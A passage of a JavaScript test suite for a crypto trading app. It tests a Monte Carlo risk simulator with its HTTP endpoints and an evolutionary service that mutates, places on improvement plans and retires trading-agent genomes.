  it("rates normal crypto volatility suitable and absurd volatility not-suitable", () => {
    const rets = normalReturns(200, 0.001, 0.02, 7);
    const ok = MC.simulateSingle({ returns: rets, horizonSteps: 30, paths: 2000, seed: 1 });
    expect(ok.riskSuitability.verdict).toBe("suitable");
    expect(ok.riskSuitability.benchmark.value).toBe(14);
    expect(ok.riskSuitability.ratioToBenchmark).toBeLessThan(0.01);
    expect(ok.riskSuitability.simulated.perStepStd).toBeLessThan(0.1);
    // Alternating ±1500% log returns: per-step std 15 > benchmark 14.
    const wild = [];
    for (let i = 0; i < 200; i++) wild.push((i % 2 ? 1 : -1) * 15);
    const bad = MC.simulateSingle({ returns: wild, horizonSteps: 30, paths: 1000, seed: 1 });
    expect(bad.riskSuitability.verdict).toBe("not-suitable");
    expect(bad.riskSuitability.simulated.perStepStd).toBeGreaterThan(14);
  });

  // ── Session view (Dan's session model, 30 Nov) ────────────────────────

  it("presents the same distribution as a whole-session P&L", () => {
    const rets = normalReturns(200, 0.001, 0.02, 7);
    const sim = MC.simulateSingle({ returns: rets, horizonSteps: 30, paths: 2000, seed: 1, sessionBankrollUsd: 500 });
    expect(sim.session.tradesInSession).toBe(30);
    expect(sim.session.bankrollUsd).toBe(500);
    expect(sim.session.unit).toBe("USD");
    expect(sim.session.probProfit).toBe(sim.scenarios.base.upsideProb);
    expect(sim.session.terminalPnl.median).toBeWithin(sim.scenarios.base.terminalReturn.percentiles.p50 * 500, 1e-9);
    expect(sim.session.probLoseHalf).toBeGreaterThanOrEqual(0);
    expect(sim.session.probLoseHalf).toBeLessThanOrEqual(1);
    expect(sim.session.probDouble).toBeGreaterThanOrEqual(0);
    expect(sim.session.note).toContain("not a promise a session profits");
    const perDollar = MC.simulateSingle({ returns: rets, horizonSteps: 30, paths: 2000, seed: 1 });
    expect(perDollar.session.bankrollUsd).toBe(null);
    expect(perDollar.session.unit).toBe("return per $1 staked");
    expect(perDollar.session.terminalPnl.median).toBeWithin(sim.scenarios.base.terminalReturn.percentiles.p50, 1e-9);
  });

  it("tradeDownside converts the base scenario to dollars without approving anything", () => {
    const svc = new MC.MonteCarloService({});
    const rets = normalReturns(200, 0.001, 0.02, 7);
    const sim = MC.simulateSingle({ returns: rets, horizonSteps: 30, paths: 2000, seed: 1 });
    const d = svc.tradeDownside(sim, 500);
    expect(d.expectedShortfall95Usd).toBeWithin(sim.scenarios.base.expectedShortfall95 * 500, 1e-9);
    expect(d.var95Usd).toBeWithin(sim.scenarios.base.var95 * 500, 1e-9);
    expect(d.disclaimer).toContain("not a prediction");
    expect(() => svc.tradeDownside(null, 500)).toThrow("base scenario");
    expect(() => svc.tradeDownside(sim, -5)).toThrow("positive number");
  });

  // ── Risk-service advisory check ────────────────────────────────────────

  it("records a simulation as advisory only — it never vetoes, even with a terrible tail", () => {
    const { svc, file } = freshRiskService();
    try {
      const good = {
        scenarios: { base: { expectedShortfall95: 0.25, var95: 0.2, downsideProb: 0.6, scenario: "base" } },
      };
      const d = svc.evaluateTrade(goodTrade({ monteCarlo: good }));
      expect(d.approved).toBe(true);
      expect(d.checks.monteCarlo.skipped).toBe(false);
      expect(d.checks.monteCarlo.simulation.expectedShortfall95).toBe(0.25);
      expect(d.reasons.includes("MONTECARLO")).toBe(false);
      expect(d.reasons.includes("MONTE_CARLO")).toBe(false);

      // A catastrophic tail (90% expected shortfall) still does not veto:
      // the simulation is a distribution, not evidence about this trade.
      const terrible = {
        scenarios: { base: { expectedShortfall95: 0.9, var95: 0.85, downsideProb: 0.95, scenario: "base" } },
      };
      const d2 = svc.evaluateTrade(goodTrade({ monteCarlo: terrible }));
      expect(d2.approved).toBe(true);
      expect(d2.reasons.includes("MONTECARLO")).toBe(false);

      // Malformed or absent simulations are recorded as skipped, never errors.
      expect(svc.evaluateTrade(goodTrade({ monteCarlo: { nonsense: true } })).checks.monteCarlo.skipped).toBe(true);
      expect(svc.evaluateTrade(goodTrade()).checks.monteCarlo.skipped).toBe(true);
    } finally {
      cleanupRisk(file);
    }
  });

  // ── HTTP endpoints ─────────────────────────────────────────────────────

  it("serves the Monte Carlo endpoints, 503 on stale feed or unsourceable candles, 400 on bad portfolio input", async () => {
    const app = require("./server.js");
    const origRegime = app.regimeService;
    const origFeed = app.dataFeedService;
    const srv = app.listen(0);
    await new Promise((resolve) => srv.once("listening", resolve));
    const base = "http://127.0.0.1:" + srv.address().port;
    try {
      const fakeRegime = {
        getCandles: async () => ({ candles: mcCandles(), source: "fake", degraded: false }),
      };
      const fakeFeed = {
        requireFresh: () => ({ ok: true, detail: "spot fresh" }),
      };
      app.setRegimeService(fakeRegime);
      app.setDataFeedService(fakeFeed);

      let r = await fetch(base + "/api/market/montecarlo/BTC?horizon=30&paths=1000&seed=42");
      expect(r.status).toBe(200);
      const body = await r.json();
      expect(body.success).toBe(true);
      expect(body.simulation.kind).toBe("monte-carlo-simulation");
      expect(["BULL", "BEAR", "CHOP", "HIGH_VOL"].includes(body.simulation.inputs.regime)).toBe(true);
      expect(body.simulation.scenarios.base.terminalReturn.percentiles.p5).toBeLessThan(body.simulation.scenarios.base.terminalReturn.percentiles.p95);
      expect(body.simulation.disclaimer).toContain("not a prediction");
      expect(body.simulation.riskSuitability.verdict).toBe("suitable");
      expect(body.simulation.session.tradesInSession).toBe(30);
      expect(body.simulation.session.note).toContain("not a promise a session profits");

      // Bankroll param adds the session view in dollars.
      r = await fetch(base + "/api/market/montecarlo/BTC?horizon=30&paths=1000&seed=42&bankroll=500");
      expect(r.status).toBe(200);
      const banked = await r.json();
      expect(banked.simulation.session.bankrollUsd).toBe(500);
      expect(banked.simulation.session.unit).toBe("USD");

      // Portfolio: real joint bootstrap through the endpoint.
      r = await fetch(base + "/api/market/montecarlo/portfolio", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ symbols: ["BTC", "ETH"], weights: { BTC: 0.6, ETH: 0.4 }, horizon: 30, paths: 1000, seed: 42 }),
      });
      expect(r.status).toBe(200);
      const pf = await r.json();
      expect(pf.success).toBe(true);
      expect(pf.simulation.correlation).toBeTruthy();
      expect(pf.simulation.correlation.symbols).toEqual(["BTC", "ETH"]);
      expect(pf.simulation.session.tradesInSession).toBe(30);

      // Bad portfolio input -> 400, never a 503 or a simulation.
      r = await fetch(base + "/api/market/montecarlo/portfolio", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ symbols: ["BTC", "ETH"], weights: { BTC: 0.6, ETH: 0.6 } }),
      });
      expect(r.status).toBe(400);
      r = await fetch(base + "/api/market/montecarlo/portfolio", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ symbols: ["BTC"], weights: { BTC: 1 } }),
      });
      expect(r.status).toBe(400);

      // Stale feed -> 503, never a simulation on old data.
      app.setDataFeedService({ requireFresh: () => ({ ok: false, detail: "spot stale" }) });
      r = await fetch(base + "/api/market/montecarlo/BTC");
      expect(r.status).toBe(503);
      expect((await r.json()).error).toBe("MONTECARLO_UNAVAILABLE");

      // Unsourceable candles -> 503.
      app.setDataFeedService(fakeFeed);
      app.setRegimeService({ getCandles: async () => { throw new Error("coingecko down"); } });
      r = await fetch(base + "/api/market/montecarlo/BTC");
      expect(r.status).toBe(503);
      expect((await r.json()).error).toBe("MONTECARLO_UNAVAILABLE");
    } finally {
      app.setRegimeService(origRegime);
      app.setDataFeedService(origFeed);
      await new Promise((resolve) => srv.close(resolve));
    }
  });

  // ── Separation from the micro-simulator + client wiring ────────────────

  it("does not build on the micro-simulator, which stays untouched", () => {
    const sim = require("./engine/sandbox/simulator.js");
    expect(typeof sim.simulateStrategy).toBe("function");
    const src = fs.readFileSync(path.join(__dirname, "services/MonteCarloService.js"), "utf8");
    // The header documents WHY the micro-simulator is not the base; the code
    // must not import it, call it, or eval strategy code like it does.
    expect(src.includes("require('./engine/sandbox/simulator.js')")).toBe(false);
    expect(src.includes("simulateStrategy(")).toBe(false);
    expect(src.includes("new Function(")).toBe(false);
    expect(src.includes("generateMockMarketData")).toBe(false);
  });

  it("index.html shows the Monte Carlo panel with the suitability and session rows", () => {
    const html = fs.readFileSync(path.join(__dirname, "index.html"), "utf8");
    expect(html).toContain("/api/market/montecarlo/");
    expect(html).toContain("renderMonteCarlo");
    expect(html).toContain("Risk vs pokies");
    expect(html).toContain("Session (");
    expect(html).toContain("not a promise a session profits");
    expect(html).toContain("Simulation, not a prediction");
  });
});

// ── Evolution (audit §8.6, Phase 6 evolution half) ─────────────────────
// Shared helpers for the evolution tests.
function evoTestElo(gen, ratings, matches, wins) {
  const agents = {};
  ["mom", "vol", "pol", "sen", "risk"].forEach((k) => {
    agents[k] = { rating: ratings[k], matches: matches[k], wins: wins[k], losses: matches[k] - wins[k] };
  });
  return { generation: gen, agents, history: [] };
}
const EVO_ADDR = "0xEVO00000000000000000000000000000000";
const EVO_RATINGS_0 = { mom: 1200, vol: 1200, pol: 1200, sen: 1200, risk: 1200 };
const EVO_M25 = { mom: 25, vol: 25, pol: 25, sen: 25, risk: 25 };
const EVO_W25 = { mom: 12, vol: 13, pol: 12, sen: 13, risk: 12 };

describe("Evolution — Genome", () => {
  const EVO = require("./services/EvolutionService.js");

  it("defaults equal the app's current constants (weight 1.0, floor 0.5, learn rate 0.15)", () => {
    const g = EVO.createGenome();
    expect(g.weight).toBe(1.0);
    expect(g.convictionFloor).toBe(0.5);
    expect(g.learnRate).toBe(0.15);
  });

  it("clamps out-of-range genes into bounds instead of accepting them", () => {
    const g = EVO.createGenome({ weight: 99, convictionFloor: 0.01, learnRate: 5 });
    expect(g.weight).toBe(2.0);
    expect(g.convictionFloor).toBe(0.5);
    expect(g.learnRate).toBe(0.30);
  });

  it("validates a good genome and rejects an out-of-range gene", () => {
    expect(EVO.validateGenome(EVO.createGenome()).ok).toBe(true);
    const bad = EVO.validateGenome({ weight: 5, convictionFloor: 0.6, learnRate: 0.15 });
    expect(bad.ok).toBe(false);
    expect(bad.errors.join(" ")).toContain("weight");
  });

  it("rejects unknown genes and any risk/cap/kill-switch field by name", () => {
    const bad = EVO.validateGenome({ weight: 1, convictionFloor: 0.6, learnRate: 0.15, riskCap: 1 });
    expect(bad.ok).toBe(false);
    expect(bad.errors.join(" ")).toContain("riskCap");
    const bad2 = EVO.validateGenome({ weight: 1, convictionFloor: 0.6, learnRate: 0.15, killSwitch: true });
    expect(bad2.ok).toBe(false);
  });

  it("the genome has exactly three genes — no risk parameter exists in it", () => {
    expect(Object.keys(EVO.GENES).sort()).toEqual(["convictionFloor", "learnRate", "weight"]);
    expect(EVO.GENES.weight.min).toBe(0.2);
    expect(EVO.GENES.weight.max).toBe(2.0);
  });
});

describe("Evolution — Mutation & Crossover", () => {
  const EVO = require("./services/EvolutionService.js");

  it("mutation stays inside gene bounds across many draws", () => {
    const rng = EVO.mulberry32(99);
    for (let i = 0; i < 200; i++) {
      const m = EVO.mutateGenome(EVO.createGenome({ weight: 2.0, convictionFloor: 0.9, learnRate: 0.30 }), rng);
      expect(EVO.validateGenome(m.genome).ok).toBe(true);
    }
  });

  it("mutation is deterministic for the same seed", () => {
    const a = EVO.mutateGenome(EVO.createGenome(), EVO.mulberry32(7));
    const b = EVO.mutateGenome(EVO.createGenome(), EVO.mulberry32(7));
    expect(a).toEqual(b);
  });

  it("the seeded PRNG streams differ across seeds", () => {
    expect(EVO.mulberry32(7)()).toBe(EVO.mulberry32(7)());
    expect(EVO.mulberry32(7)() === EVO.mulberry32(8)()).toBe(false);
  });

  it("crossover of identical parents stays within the mutation bound of the parent", () => {
    const parent = EVO.createGenome({ weight: 1.4, convictionFloor: 0.7, learnRate: 0.2 });
    const child = EVO.crossoverGenomes(parent, parent, EVO.mulberry32(3));
    // Irwin-Hall gauss is bounded by ~1.73 sigma; 2 sigma is a safe envelope.
    expect(Math.abs(child.genome.weight - 1.4)).toBeLessThanOrEqual(2 * EVO.MUTATION_SIGMA.weight);
    expect(Math.abs(child.genome.convictionFloor - 0.7)).toBeLessThanOrEqual(2 * EVO.MUTATION_SIGMA.convictionFloor);
    expect(EVO.validateGenome(child.genome).ok).toBe(true);
  });

  it("crossover blends the parents: the child weight sits between them (within mutation)", () => {
    const hi = EVO.createGenome({ weight: 2.0 });
    const lo = EVO.createGenome({ weight: 0.2 });
    const child = EVO.crossoverGenomes(hi, lo, EVO.mulberry32(11));
    expect(child.genome.weight).toBeGreaterThanOrEqual(0.2 - 2 * EVO.MUTATION_SIGMA.weight);
    expect(child.genome.weight).toBeLessThanOrEqual(2.0 + 2 * EVO.MUTATION_SIGMA.weight);
    expect(Math.abs(child.genome.weight - 1.1)).toBeLessThan(0.15);
    expect(child.deltas.length).toBeGreaterThanOrEqual(0);
  });
});

describe("Evolution — Selection & Noise", () => {
  const EVO = require("./services/EvolutionService.js");

  function runTwoGenerations(seed) {
    const svc = new EVO.EvolutionService({ seed: seed || 1234 });
    let r = svc.processEloSync(evoTestElo(0, EVO_RATINGS_0, EVO_M25, EVO_W25), null, EVO_ADDR);
    const state0 = r.state;
    r = svc.processEloSync(
      evoTestElo(1, { mom: 1290, vol: 1210, pol: 1140, sen: 1200, risk: 1200 },
        { mom: 35, vol: 35, pol: 35, sen: 35, risk: 35 },
        { mom: 20, vol: 19, pol: 14, sen: 18, risk: 18 }),
      state0, EVO_ADDR);
    return { svc, r };
  }

  it("a generation crossing replaces the worst non-PIP voter, archives the old version, population stays 5", () => {
    const { r } = runTwoGenerations();
    expect(r.events.length).toBe(1);
    const ev = r.events[0];
    // pol fails (2/10) so it opens a PIP and is protected; sen is the
    // worst voter without one, so sen is the selection.
    expect(ev.selection.replacedAgent).toBe("sen");
    expect(ev.selection.oldVersionId).toBe("sen@v1");
    expect(ev.selection.newVersionId).toBe("sen@v2");
    expect(ev.selection.parentVersionId).toBe("mom@v1");
    expect(r.state.versions.sen.id).toBe("sen@v2");
    expect(r.state.versions.sen.parentId).toBe("mom@v1");
    expect(Object.keys(r.state.versions).length).toBe(5);
    expect(r.state.retired.length).toBe(1);
    expect(r.state.retired[0].id).toBe("sen@v1");
    expect(r.state.retired[0].retiredReason).toContain("superseded at generation 1");
  });

  it("no crossing means no selection and no events", () => {
    const svc = new EVO.EvolutionService({ seed: 5 });
    let r = svc.processEloSync(evoTestElo(0, EVO_RATINGS_0, EVO_M25, EVO_W25), null, EVO_ADDR);
    r = svc.processEloSync(evoTestElo(0, EVO_RATINGS_0, EVO_M25, EVO_W25), r.state, EVO_ADDR);
    expect(r.events.length).toBe(0);
    expect(r.summary.processed).toBe(0);
  });

  it("a small leader gap is labelled noise, with the reason recorded", () => {
    const sep = EVO.assessSeparation({ mom: 1250, vol: 1200, pol: 1180, sen: 1200, risk: 1200 }, 10);
    expect(sep.label).toBe("noise");
    expect(sep.gap).toBe(50);
    expect(sep.noiseBand).toBeGreaterThan(50);
    const { r } = runTwoGenerations();
    const ev = r.events[0];
    // gap 80 vs band 50.6 is 'weak' here, not noise; build a noise case directly.
    expect(ev.separation.label).toBe("weak");
    const svc = new EVO.EvolutionService({ seed: 9 });
    let s = svc.processEloSync(evoTestElo(0, EVO_RATINGS_0, EVO_M25, EVO_W25), null, EVO_ADDR).state;
    const r2 = svc.processEloSync(
      evoTestElo(1, { mom: 1240, vol: 1200, pol: 1190, sen: 1210, risk: 1200 },
        { mom: 35, vol: 35, pol: 35, sen: 35, risk: 35 },
        { mom: 18, vol: 17, pol: 16, sen: 17, risk: 17 }),
      s, EVO_ADDR);
    expect(r2.events[0].separation.label).toBe("noise");
    expect(r2.events[0].notes.join(" ")).toContain("Selection on noise");
  });

  it("a large leader gap is labelled meaningful", () => {
    const sep = EVO.assessSeparation({ mom: 1400, vol: 1200, pol: 1180, sen: 1200, risk: 1200 }, 10);
    expect(sep.label).toBe("meaningful");
    expect(sep.gap).toBe(200);
  });

  it("the service never fabricates generations: first sync at gen 5 only establishes a baseline", () => {
    const svc = new EVO.EvolutionService({ seed: 5 });
    const r = svc.processEloSync(
      evoTestElo(5, { mom: 1300, vol: 1250, pol: 1150, sen: 1200, risk: 1200 },
        { mom: 75, vol: 75, pol: 75, sen: 75, risk: 75 },
        { mom: 40, vol: 38, pol: 30, sen: 37, risk: 37 }),
      null, EVO_ADDR);
    expect(r.events.length).toBe(0);
    expect(r.summary.processed).toBe(0);
    expect(r.state.lastProcessedGeneration).toBe(5);
    expect(r.state.baselineNote).toContain("generation 5");
    expect(r.state.baselineNote).toContain("No history invented");
    expect(Object.keys(r.state.versions).length).toBe(5);
  });

  it("a backwards generation is ignored, never rewound", () => {
    const svc = new EVO.EvolutionService({ seed: 5 });
    let r = svc.processEloSync(evoTestElo(0, EVO_RATINGS_0, EVO_M25, EVO_W25), null, EVO_ADDR);
    r = svc.processEloSync(
      evoTestElo(2, { mom: 1300, vol: 1200, pol: 1150, sen: 1200, risk: 1200 },
        { mom: 45, vol: 45, pol: 45, sen: 45, risk: 45 },
        { mom: 27, vol: 22, pol: 16, sen: 22, risk: 22 }),
      r.state, EVO_ADDR);
    expect(r.state.lastProcessedGeneration).toBe(2);
    const r2 = svc.processEloSync(evoTestElo(1, EVO_RATINGS_0, EVO_M25, EVO_W25), r.state, EVO_ADDR);
    expect(r2.events.length).toBe(0);
    expect(r2.state.lastProcessedGeneration).toBe(2);
  });

  it("the same seed and inputs give identical genomes (deterministic)", () => {
    const run = () => {
      const svc = new EVO.EvolutionService({ seed: 1234 });
      let s = svc.processEloSync(evoTestElo(0, EVO_RATINGS_0, EVO_M25, EVO_W25), null, EVO_ADDR).state;
      for (let g = 1; g <= 3; g++) {
        const rr = svc.processEloSync(
          evoTestElo(g, { mom: 1290 + g * 20, vol: 1210 + g * 5, pol: 1140 - g * 20, sen: 1200 + g * 5, risk: 1200 },
            { mom: 25 + g * 10, vol: 25 + g * 10, pol: 25 + g * 10, sen: 25 + g * 10, risk: 25 + g * 10 },
            { mom: 12 + g * 7, vol: 13 + g * 6, pol: 12 + g * 2, sen: 13 + g * 5, risk: 12 + g * 5 }),
          s, EVO_ADDR);
        s = rr.state;
      }
      return svc.genomesForClient(s);
    };
    expect(run()).toEqual(run());
  });
});

describe("Evolution — PIPs & Retirement", () => {
  const EVO = require("./services/EvolutionService.js");

  function failingRun() {
    // pol fails every window (2/10); mom leads. Returns the service and
    // the state after the baseline sync.
    const svc = new EVO.EvolutionService({ seed: 1234 });
    let s = svc.processEloSync(evoTestElo(0, EVO_RATINGS_0, EVO_M25, EVO_W25), null, EVO_ADDR).state;
    return { svc, s };
  }
  function genElo(g, polWins) {
    return evoTestElo(g,
      { mom: 1290 + (g - 1) * 40, vol: 1210 + (g - 1) * 10, pol: 1140 - (g - 1) * 40, sen: 1200 + (g - 1) * 10, risk: 1200 },
      { mom: 25 + g * 10, vol: 25 + g * 10, pol: 25 + g * 10, sen: 25 + g * 10, risk: 25 + g * 10 },
      { mom: 12 + g * 8, vol: 13 + g * 6, pol: 12 + polWins, sen: 13 + g * 5, risk: 12 + g * 6 });
  }

  it("a PIP opens below 40% windowed WR: weight capped at 0.4, learn rate bumped, trigger recorded", () => {
    const { svc, s } = failingRun();
    // Give the leader a higher conviction floor so the PIP's floor move
    // is observable (halfway from 0.5 toward 0.7 = 0.6).
    s.versions.mom.genome.convictionFloor = 0.7;
    const r = svc.processEloSync(genElo(1, 2), s, EVO_ADDR);
    const pip = r.events[0].pips.find((p) => p.agent === "pol");
    expect(pip.action).toBe("opened");
    expect(pip.windowWr).toBe(0.2);
    expect(pip.trigger.threshold).toBe(0.4);
    expect(r.state.versions.pol.status).toBe("ON_PIP");
    expect(r.state.versions.pol.genome.weight).toBe(0.4);
    expect(r.state.versions.pol.genome.learnRate).toBe(0.2);
    expect(r.state.versions.pol.genome.convictionFloor).toBe(0.6);
    expect(pip.changes.length).toBe(3);
  });

  it("no PIP opens when the window has fewer than 5 matches, even at 0% win rate", () => {
    const svc = new EVO.EvolutionService({ seed: 5 });
    let s = svc.processEloSync(evoTestElo(0, EVO_RATINGS_0, EVO_M25, EVO_W25), null, EVO_ADDR).state;
    const r = svc.processEloSync(
      evoTestElo(1, { mom: 1220, vol: 1200, pol: 1180, sen: 1200, risk: 1200 },
        { mom: 28, vol: 28, pol: 28, sen: 28, risk: 28 },
        { mom: 14, vol: 14, pol: 12, sen: 14, risk: 14 }),
      s, EVO_ADDR);
    expect(r.events[0].pips.length).toBe(0);
    expect(r.state.versions.pol.status).toBe("ACTIVE");
  });

  it("a PIP recovers at 45%+ windowed WR: status ACTIVE, pre-PIP genome restored", () => {
    const { svc, s } = failingRun();
    let state = svc.processEloSync(genElo(1, 2), s, EVO_ADDR).state;
    expect(state.versions.pol.status).toBe("ON_PIP");
    // genElo's polWins is the CUMULATIVE increment from the baseline
    // (gen 1 took 2), so 8 here is a 6/10 window in generation 2.
    const r = svc.processEloSync(genElo(2, 8), state, EVO_ADDR);
    const pip = r.events[0].pips.find((p) => p.agent === "pol");
    expect(pip.action).toBe("recovered");
    expect(pip.windowWr).toBe(0.6);
    expect(r.state.versions.pol.status).toBe("ACTIVE");
    expect(r.state.versions.pol.pip).toBe(null);
    expect(r.state.versions.pol.genome.weight).toBe(1.0);
    expect(r.state.versions.pol.genome.learnRate).toBe(0.15);
  });

  it("a second failing review still fails (not retired yet); the third retires the version", () => {
    const { svc, s } = failingRun();
    let state = svc.processEloSync(genElo(1, 2), s, EVO_ADDR).state;
    let r = svc.processEloSync(genElo(2, 2), state, EVO_ADDR);
    let pip = r.events[0].pips.find((p) => p.agent === "pol");
    expect(pip.action).toBe("still-failing");
    expect(pip.consecutiveFailures).toBe(1);
    expect(r.state.versions.pol.status).toBe("ON_PIP");
    state = r.state;
    r = svc.processEloSync(genElo(3, 2), state, EVO_ADDR);
    pip = r.events[0].pips.find((p) => p.agent === "pol");
    expect(pip.action).toBe("retired");
    expect(pip.consecutiveFailures).toBe(2);
    expect(r.events[0].retirements.length).toBe(1);
    expect(r.events[0].retirements[0].agent).toBe("pol");
    expect(r.events[0].retirements[0].versionId).toBe("pol@v1");
    expect(r.state.versions.pol.id).toBe("pol@v2");
    expect(r.state.versions.pol.source).toBe("retirement-replacement");
    expect(r.state.versions.pol.status).toBe("ACTIVE");
    expect(r.state.retiredLineages).toContain("pol@v1");
    expect(Object.keys(r.state.versions).length).toBe(5);
  });

  it("the risk agent is never PIP'd or retired, even with a 0% window and the lowest rating", () => {
    const svc = new EVO.EvolutionService({ seed: 5 });
    let s = svc.processEloSync(evoTestElo(0, EVO_RATINGS_0, EVO_M25, EVO_W25), null, EVO_ADDR).state;
    for (let g = 1; g <= 3; g++) {
      const r = svc.processEloSync(
        evoTestElo(g, { mom: 1250, vol: 1220, pol: 1200, sen: 1210, risk: 800 },
          { mom: 25 + g * 10, vol: 25 + g * 10, pol: 25 + g * 10, sen: 25 + g * 10, risk: 25 + g * 10 },
          { mom: 12 + g * 6, vol: 13 + g * 6, pol: 12 + g * 5, sen: 13 + g * 5, risk: 12 + g * 0 }),
        s, EVO_ADDR);
      s = r.state;
    }
    expect(s.versions.risk.id).toBe("risk@v1");
    expect(s.versions.risk.status).toBe("ACTIVE");
    expect(s.versions.risk.pip).toBe(null);
    expect(s.retired.some((v) => v.agent === "risk")).toBe(false);
  });

  it("a PIP protects its agent from selection: the worst non-PIP voter is replaced instead", () => {
    const { svc, s } = failingRun();
    const r = svc.processEloSync(genElo(1, 2), s, EVO_ADDR);
    // pol is bottom (1140) and on a PIP; selection must skip it.
    expect(r.state.versions.pol.status).toBe("ON_PIP");
    expect(r.events[0].selection.replacedAgent).toBe("sen");
    expect(r.state.versions.sen.id).toBe("sen@v2");
  });
});

describe("Evolution — Ancestry & Retirement Archive", () => {
  const EVO = require("./services/EvolutionService.js");

  it("ancestry traces a version back through its parents to the initial version", () => {
    const svc = new EVO.EvolutionService({ seed: 1234 });
    let s = svc.processEloSync(evoTestElo(0, EVO_RATINGS_0, EVO_M25, EVO_W25), null, EVO_ADDR).state;
    for (let g = 1; g <= 3; g++) {
      const r = svc.processEloSync(
        evoTestElo(g, { mom: 1290 + (g - 1) * 40, vol: 1210 + (g - 1) * 10, pol: 1140 - (g - 1) * 40, sen: 1200 + (g - 1) * 10, risk: 1200 },
          { mom: 25 + g * 10, vol: 25 + g * 10, pol: 25 + g * 10, sen: 25 + g * 10, risk: 25 + g * 10 },
          { mom: 12 + g * 8, vol: 13 + g * 6, pol: 12 + g * 2, sen: 13 + g * 5, risk: 12 + g * 6 }),
        s, EVO_ADDR);
      s = r.state;
    }
    const chain = svc.ancestryOf(s, "pol");
    expect(chain[0].id).toBe("pol@v2");
    expect(chain[chain.length - 1].id).toBe("mom@v1");
    expect(chain[chain.length - 1].source).toBe("initial");
  });

  it("retired versions are never deleted: the archive keeps every superseded and PIP-retired version", () => {
    const svc = new EVO.EvolutionService({ seed: 1234 });
    let s = svc.processEloSync(evoTestElo(0, EVO_RATINGS_0, EVO_M25, EVO_W25), null, EVO_ADDR).state;
    for (let g = 1; g <= 3; g++) {
      const r = svc.processEloSync(
        evoTestElo(g, { mom: 1290 + (g - 1) * 40, vol: 1210 + (g - 1) * 10, pol: 1140 - (g - 1) * 40, sen: 1200 + (g - 1) * 10, risk: 1200 },
          { mom: 25 + g * 10, vol: 25 + g * 10, pol: 25 + g * 10, sen: 25 + g * 10, risk: 25 + g * 10 },
          { mom: 12 + g * 8, vol: 13 + g * 6, pol: 12 + g * 2, sen: 13 + g * 5, risk: 12 + g * 6 }),
        s, EVO_ADDR);
      s = r.state;
    }
    const ids = s.retired.map((v) => v.id);
    expect(ids).toContain("pol@v1");
    expect(ids).toContain("sen@v1");
    expect(s.retired.length).toBeGreaterThanOrEqual(4);
    expect(s.retired.every((v) => v.status === "RETIRED" && v.retiredReason)).toBe(true);
  });
});

describe("Evolution — Results Store & Lab Gate", () => {
  const EVO = require("./services/EvolutionService.js");
  const LAB = require("./services/LabResultsStore.js");

  it("indexes the repo ROUND docs: every verdict fails, cumulative passes are zero", () => {
    const store = new LAB.LabResultsStore({ rootDir: __dirname });
    const s = store.getSummary();
    expect(s.files).toBeGreaterThanOrEqual(10);
    expect(s.totals.gatedTests).toBeGreaterThanOrEqual(100);
    expect(s.totals.passes).toBe(0);
    expect(s.passedFamilies.length).toBe(0);
    expect(s.failedFamilies.length).toBeGreaterThanOrEqual(10);
    expect(s.rounds.every((r) => r.verdict === "fail" || r.verdict === "unknown")).toBe(true);
  });

  it("every generation event carries the lab gate snapshot (no edge)", () => {
    const store = new LAB.LabResultsStore({ rootDir: __dirname });
    const svc = new EVO.EvolutionService({ seed: 5, labStore: store });
    let s = svc.processEloSync(evoTestElo(0, EVO_RATINGS_0, EVO_M25, EVO_W25), null, EVO_ADDR).state;
    const r = svc.processEloSync(
      evoTestElo(1, { mom: 1250, vol: 1210, pol: 1180, sen: 1200, risk: 1200 },
        { mom: 35, vol: 35, pol: 35, sen: 35, risk: 35 },
        { mom: 18, vol: 17, pol: 15, sen: 17, risk: 17 }),
      s, EVO_ADDR);
    expect(r.events[0].labGate.passes).toBe(0);
    expect(r.events[0].labGate.gatedTests).toBeGreaterThanOrEqual(100);
  });

  it("an empty directory returns an empty summary, not an error", () => {
    const fs = require("fs");
    const os = require("os");
    const path = require("path");
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "evo-lab-"));
    const store = new LAB.LabResultsStore({ rootDir: tmp });
    const s = store.getSummary();
    expect(s.files).toBe(0);
    expect(s.totals.gatedTests).toBe(0);
    expect(s.totals.passes).toBe(0);
    expect(s.rounds).toEqual([]);
  });
});

describe("Evolution — Safety Guards", () => {
  it("the service imports nothing executable: no requires, no fetch, no eval, no wallet, no env", () => {
    const fs = require("fs");
    const path = require("path");
    const src = fs.readFileSync(path.join(__dirname, "services/EvolutionService.js"), "utf8");
    expect(src.includes("require(")).toBe(false);
    expect(src.includes("fetch(")).toBe(false);
    expect(src.includes("new Function(")).toBe(false);
    expect(src.includes("OnchainExecutionEngine")).toBe(false);
    expect(src.includes("process.env")).toBe(false);
    expect(src.includes("mm.")).toBe(false);
  });

  it("malformed ELO input never throws: it establishes a baseline at generation 0", () => {
    const EVO = require("./services/EvolutionService.js");
    const svc = new EVO.EvolutionService({ seed: 5 });
    const r1 = svc.processEloSync(null, null, EVO_ADDR);
    expect(r1.state.lastProcessedGeneration).toBe(0);
    expect(r1.events.length).toBe(0);
    const r2 = svc.processEloSync({}, null, EVO_ADDR);
    expect(r2.state.lastProcessedGeneration).toBe(0);
  });
});

describe("Evolution — HTTP Endpoints", () => {
  // Unique per run: evolution state persists in data/trade_arena.json, so
  // a fixed address would already sit at generation 1 on repeat runs and
  // the crossing below would never fire (processed 0, not 1). A fresh
  // address per run keeps the test hermetic; production semantics
  // (baseline-only on first sync, backwards generations ignored) are
  // untouched. OTHER only needs to differ from ADDR for the 403 check.
  const ADDR = "0xEVOHTTP" + Date.now().toString(36).toUpperCase() + Math.floor(Math.random() * 0xffffff).toString(16).toUpperCase().padStart(6, "0");
  const OTHER = "0xEVOHTTP00000000000000000000000000000001";

  it("POST /api/user/elo with a generation crossing returns an evolution summary; GET /api/evolution/:address round-trips it (401 without session, 403 for another address)", async () => {
    const app = require("./server.js");
    const db = require("./data/database.js");
    const server = app.listen(0);
    const base = `http://127.0.0.1:${server.address().port}`;
    try {
      // Sessions are created directly in the same store requireSession
      // reads (db.createSession is what the sign-in handler calls):
      // the suite's earlier rate-limit test hammers /api/user/signin
      // 120 times, exhausting the 100-per-15min sign-in limiter, so an
      // HTTP login here would 429. The login flow itself is covered by
      // the ELO workflow test, which runs before that hammer test.
      const sid = db.createSession(ADDR, 0).id;

      const postElo = async (gen, ratings, wins) => {
        const res = await fetch(`${base}/api/user/elo/${ADDR}`, {
          method: "POST",
